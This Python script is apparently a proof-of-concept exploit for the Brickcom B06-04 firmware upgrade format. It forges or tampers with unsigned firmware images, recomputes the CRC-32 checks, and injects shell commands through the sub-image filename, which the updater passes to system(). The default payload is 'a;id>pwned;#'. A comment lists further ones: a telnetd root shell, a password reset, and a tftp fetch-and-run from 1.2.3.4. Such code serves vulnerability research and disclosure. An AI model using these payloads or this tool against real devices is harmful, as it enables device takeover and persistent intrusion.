#!/usr/bin/env python3
"""Brickcom B06-04 firmware image tool: parse / verify / forge / tamper.

Image layout (reverse engineered from lib/libfwupgrade.so, functions
dump_main_header@0xEA8, dump_sub_header@0xFF8, check_main_crc@0x10C0,
check_sub_crc@0x140C, take_sub_file_from_fw@0x148C, fw_upgrade@0x23BC):

  main header, 60 bytes (0x00)
    +0x00 u32 magic           0x78EB0738   (check_magic_id@0x1140; skipped when brand == 0)
    +0x04 u32 brand           0x00010001   (check_brand_id@0x11CC;  skipped when 0xFFFFFFFF)
    +0x08 u32 customized_code 0x00010000   (check_customized_code@0x1258)
    +0x0C u32 hardware_id     0x00000500   (check_memory_size@0x12E4 low byte, check_flash_size@0x1374 high byte)
    +0x10 u32 extend_info     0
    +0x14 char fw_version[32]
    +0x34 u32 imagesz         whole file length
    +0x38 u32 crc32           zlib crc32 over the whole file with this field zeroed (check_main_crc@0x10C0)
  then, until offset == imagesz:
    sub header, 44 bytes
      +0x00 u32 image_type    1=kernel/mtd1, 0x10000001=rootfs/mtd2, 0x30000001=boot/mtd0,
                             0x50000001=/data/Activex.cfg, 0x60000001=/data/Activex.cab, 0x70000001=mtd5
      +0x04 u32 imagesz       sub-image length INCLUDING this 44-byte header
      +0x08 u32 crc32         zlib crc32 over sub-image (header + data) with this field zeroed
      +0x0C char filename[32] -> sprintf("/tmp/%s", filename)      (take_sub_file_from_fw@0x1580-0x15A0)
                             -> sprintf("nandwrite -p /dev/mtd1 %s; sync", path); system(path)
                                (deal_extraction_file@0x1F78, system@PLT 0xB00)
    data (imagesz - 44 bytes)
    1 separator byte (0xFF)

There is no signature, MAC, key or nonce anywhere in the format: the only
integrity value is the plain CRC-32 that the writer of the image computes.

Usage (Python >= 3.6, standard library only; run with `python3 -I`):
  make_poc.py parse  <vendor.img>                 print header/sub-image table and re-compute every CRC
  make_poc.py forge  <out.img> [--inject CMD] [--type T] [--size N]
                                                   build an attacker image from scratch (no vendor material)
  make_poc.py tamper <vendor.img> <out.img> [--inject CMD]
                                                   take the vendor image, change one kernel payload byte and the
                                                   kernel sub-image filename, re-compute the CRCs
  make_poc.py break  <in.img> <out.img>           flip one payload byte WITHOUT fixing the CRC (negative control)
"""
import argparse
import struct
import sys
import zlib

MAGIC = 0x78EB0738
MAIN_LEN = 0x3C
SUB_LEN = 0x2C
TYPES = {0x1: "kernel->mtd1", 0x10000001: "rootfs->mtd2", 0x30000001: "boot->mtd0",
         0x50000001: "/data/Activex.cfg", 0x60000001: "/data/Activex.cab", 0x70000001: "mtd5"}
# filename -> path "/tmp/a;id>pwned;#" -> command "nandwrite -p /dev/mtd1 /tmp/a;id>pwned;#; sync"
# (the filename must stay a single path component, so no "/" in the injected part; the command
# runs with the updater's cwd). Other strings that fit the 31 bytes: "a;telnetd -p1337 -l sh;#",
# "a;echo a:a|chpasswd;#", "a;tftp -g -r x 1.2.3.4|sh;#"
DEFAULT_INJECT = "a;id>pwned;#"


def crc(data):
    return zlib.crc32(data) & 0xFFFFFFFF


def main_header(buf):
    v = bytes(buf[:MAIN_LEN])
    if len(v) < MAIN_LEN:
        raise ValueError("file too short")
    magic, brand, custom, hw, ext = struct.unpack_from("<5I", v, 0)
    fwver = v[0x14:0x34].split(b"\0", 1)[0].decode("latin1")
    imagesz, crcfield = struct.unpack_from("<2I", v, 0x34)
    return dict(magic=magic, brand=brand, customized_code=custom, hardware_id=hw, extend_info=ext,
                fw_version=fwver, imagesz=imagesz, crc32=crcfield)


def sub_header(buf, off):
    typ, size, crcfield = struct.unpack_from("<3I", buf, off)
    name = buf[off + 0xC:off + SUB_LEN].split(b"\0", 1)[0].decode("latin1")
    return dict(offset=off, image_type=typ, imagesz=size, crc32=crcfield, filename=name)


def iter_subs(buf):
    """Yield sub-image dicts exactly like fw_upgrade's loop (offset = 0x3C, offset += imagesz + 1)."""
    off = MAIN_LEN
    while off < main_header(buf)["imagesz"]:
        h = sub_header(buf, off)
        h["data_offset"] = off + SUB_LEN
        h["data_len"] = h["imagesz"] - SUB_LEN
        h["sep"] = buf[off + h["imagesz"]] if off + h["imagesz"] < len(buf) else None
        yield h
        off += h["imagesz"] + 1


def main_crc(buf):
    return crc(buf[:0x38] + b"\0\0\0\0" + buf[MAIN_LEN:main_header(buf)["imagesz"]])


def sub_crc(buf, h):
    s = buf[h["offset"]:h["offset"] + h["imagesz"]]
    return crc(s[:8] + b"\0\0\0\0" + s[12:])


def finish(buf):
    """Fill imagesz + crc32 of the main header (what a vendor build script - or an attacker - does last)."""
    buf = bytearray(buf)
    struct.pack_into("<I", buf, 0x34, len(buf))
    struct.pack_into("<I", buf, 0x38, 0)
    struct.pack_into("<I", buf, 0x38, crc(bytes(buf)))
    return bytes(buf)


def cmd_parse(path):
    buf = open(path, "rb").read()
    m = main_header(buf)
    print("file      : %s (%d bytes)" % (path, len(buf)))
    print("magic     : 0x%08X %s" % (m["magic"], "OK" if m["magic"] == MAGIC else "(mismatch)"))
    print("brand     : 0x%08X    customized_code: 0x%08X" % (m["brand"], m["customized_code"]))
    print("hardware  : 0x%08X    extend_info    : 0x%08X" % (m["hardware_id"], m["extend_info"]))
    print("fw_version: %r" % m["fw_version"])
    print("imagesz   : 0x%X (%d) %s" % (m["imagesz"], m["imagesz"], "OK" if m["imagesz"] == len(buf) else "(!= file length)"))
    got = main_crc(buf)
    print("main crc32: header 0x%08X  recomputed 0x%08X  %s" % (m["crc32"], got, "MATCH" if got == m["crc32"] else "MISMATCH"))
    print("signature : none (format has no signature field; checks are magic/brand/custom/hw + plain CRC-32)")
    print("%-10s %-11s %-9s %-13s %-9s %s" % ("hdr_off", "type", "imagesz", "crc32(hdr)", "crc(calc)", "filename"))
    for h in iter_subs(buf):
        c = sub_crc(buf, h)
        print("0x%08X  0x%08X 0x%07X 0x%08X    0x%08X %s %-22r [%s] sep=0x%02X" % (
            h["offset"], h["image_type"], h["imagesz"], h["crc32"], c, "OK " if c == h["crc32"] else "BAD",
            h["filename"], TYPES.get(h["image_type"], "?"), h["sep"] if h["sep"] is not None else 0xFF))
    return 0


def cmd_forge(out, inject, typ, size):
    name = inject.encode("latin1")
    if len(name) > 31:
        sys.exit("inject string must fit in filename[32] with a NUL (max 31 bytes)")
    if any(c in name for c in b"/\0") or not name or name[0] in b"-":
        sys.exit("inject string must not contain '/' or NUL and must not start with '-'")
    payload = b"".join(b"ATTACKER PAYLOAD B06-04 %08d\n" % i for i in range(size // 32 + 1))[:size]
    sub = bytearray(struct.pack("<3I", typ, SUB_LEN + len(payload), 0) + name.ljust(32, b"\0") + payload)
    struct.pack_into("<I", sub, 8, crc(sub))
    fwver = b"v3.7.0.37R_build 1".ljust(32, b"\0")
    hdr = struct.pack("<5I", MAGIC, 0x00010001, 0x00010000, 0x00000500, 0) + fwver + b"\0\0\0\0\0\0\0\0"
    img = finish(hdr + bytes(sub) + b"\xff")
    open(out, "wb").write(img)
    h = sub_header(img, MAIN_LEN)
    print("forged %s: %d bytes, type=0x%X (%s), filename=%r, imagesz=%d, sub crc32=0x%08X, main crc32=0x%08X" % (
        out, len(img), typ, TYPES.get(typ, "?"), h["filename"], h["imagesz"], h["crc32"], main_header(img)["crc32"]))
    return 0


def cmd_tamper(src, out, inject):
    buf = bytearray(open(src, "rb").read())
    subs = list(iter_subs(buf))
    k = [h for h in subs if h["image_type"] == 1][0]
    # 1) one byte of the kernel payload (the last data byte) - would break any real signature
    p = k["data_offset"] + k["data_len"] - 1
    print("kernel payload byte @0x%X: 0x%02X -> 0x%02X" % (p, buf[p], buf[p] ^ 0xFF))
    buf[p] ^= 0xFF
    struct.pack_into("<I", buf, k["offset"] + 8, 0)
    struct.pack_into("<I", buf, k["offset"] + 8, crc(bytes(buf[k["offset"]:k["offset"] + k["imagesz"]])))
    # 2) the kernel sub-image filename (never authenticated: only covered by the re-computed CRC-32)
    name = inject.encode("latin1")
    if len(name) > 31:
        sys.exit("inject string must fit in filename[32] with a NUL (max 31 bytes)")
    print("kernel filename @0x%X: %r -> %r" % (k["offset"] + 0xC, k["filename"], inject))
    buf[k["offset"] + 0xC:k["offset"] + SUB_LEN] = name.ljust(32, b"\0")
    struct.pack_into("<I", buf, k["offset"] + 8, 0)
    struct.pack_into("<I", buf, k["offset"] + 8, crc(bytes(buf[k["offset"]:k["offset"] + k["imagesz"]])))
    struct.pack_into("<I", buf, 0x38, 0)
    struct.pack_into("<I", buf, 0x38, crc(bytes(buf)))
    open(out, "wb").write(bytes(buf))
    print("wrote %s (%d bytes): kernel sub crc32=0x%08X, main crc32=0x%08X" % (
        out, len(buf), sub_header(bytes(buf), k["offset"])["crc32"], main_header(bytes(buf))["crc32"]))
    return 0


def cmd_break(src, out):
    buf = bytearray(open(src, "rb").read())
    k = [h for h in iter_subs(buf) if h["image_type"] == 1][0]
    p = k["data_offset"] + 16
    buf[p] ^= 0xFF
    open(out, "wb").write(bytes(buf))
    print("wrote %s: payload byte @0x%X flipped, CRC fields left untouched" % (out, p))
    return 0


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    sub = ap.add_subparsers(dest="cmd")
    a = sub.add_parser("parse"); a.add_argument("img")
    a = sub.add_parser("forge"); a.add_argument("out")
    a.add_argument("--inject", default=DEFAULT_INJECT); a.add_argument("--type", type=lambda x: int(x, 0), default=1)
    a.add_argument("--size", type=int, default=2048)
    a = sub.add_parser("tamper"); a.add_argument("src"); a.add_argument("out"); a.add_argument("--inject", default=DEFAULT_INJECT)
    a = sub.add_parser("break"); a.add_argument("src"); a.add_argument("out")
    args = ap.parse_args()
    if args.cmd == "parse":
        sys.exit(cmd_parse(args.img))
    if args.cmd == "forge":
        sys.exit(cmd_forge(args.out, args.inject, args.type, args.size))
    if args.cmd == "tamper":
        sys.exit(cmd_tamper(args.src, args.out, args.inject))
    if args.cmd == "break":
        sys.exit(cmd_break(args.src, args.out))
    ap.print_help()


if __name__ == "__main__":
    main()
